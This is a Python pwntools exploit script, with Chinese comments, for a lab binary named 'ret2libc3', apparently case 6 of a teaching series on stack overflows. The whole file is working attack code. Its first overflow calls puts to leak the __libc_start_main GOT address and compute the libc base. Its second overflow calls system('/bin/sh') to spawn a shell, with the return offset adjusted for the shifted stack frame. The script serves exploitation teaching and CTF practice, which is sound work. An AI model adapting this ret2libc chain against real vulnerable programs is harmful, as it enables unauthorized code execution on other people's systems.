#!/usr/bin/env python3
"""案例 6 ret2libc3：既没有 system@plt，也没有 "/bin/sh"。
第一段溢出用 puts@plt 打印 GOT 中的 __libc_start_main 地址，再返回 main；
据泄露值算出 libc 基址，第二段溢出调用 libc 中的 system("/bin/sh")。"""
import common
from pwn import ELF, log, p32, u32


def run():
    elf = common.load("ret2libc3")
    libc = ELF(common.LOCAL_LIBC, checksec=False)
    log.info("运行时 libc：%s", common.LOCAL_LIBC)

    puts_plt = elf.plt["puts"]
    main = elf.symbols["main"]
    got = elf.got["__libc_start_main"]
    log.info("puts@plt = %#x，main = %#x，__libc_start_main@got = %#x",
             puts_plt, main, got)

    stage1 = b"A" * common.RET_OFFSET + p32(puts_plt) + p32(main) + p32(got)
    io = common.spawn("ret2libc3")
    io.recvuntil(b"Can you find it !?")
    io.sendline(stage1)
    leak = u32(io.recvn(4))
    base = leak - libc.symbols["__libc_start_main"]
    log.info("泄露 __libc_start_main = %#x -> libc 基址 = %#x", leak, base)
    if base & 0xFFF:
        raise RuntimeError(f"基址未页对齐：{base:#x}")

    system = base + libc.symbols["system"]
    binsh = base + next(libc.search(b"/bin/sh"))
    log.info("system = %#x，/bin/sh = %#x", system, binsh)

    # 第二次进入 main 时 ebp 比第一次高 8 字节，缓冲区到返回地址短了 8 字节
    SECOND_OFFSET = common.RET_OFFSET - 8
    io.recvuntil(b"Can you find it !?")
    stage2 = b"A" * SECOND_OFFSET + p32(system) + p32(0xDEADBEEF) + p32(binsh)
    io.sendline(stage2)
    common.pwned(io, "ret2libc3")


if __name__ == "__main__":
    common.run(run)
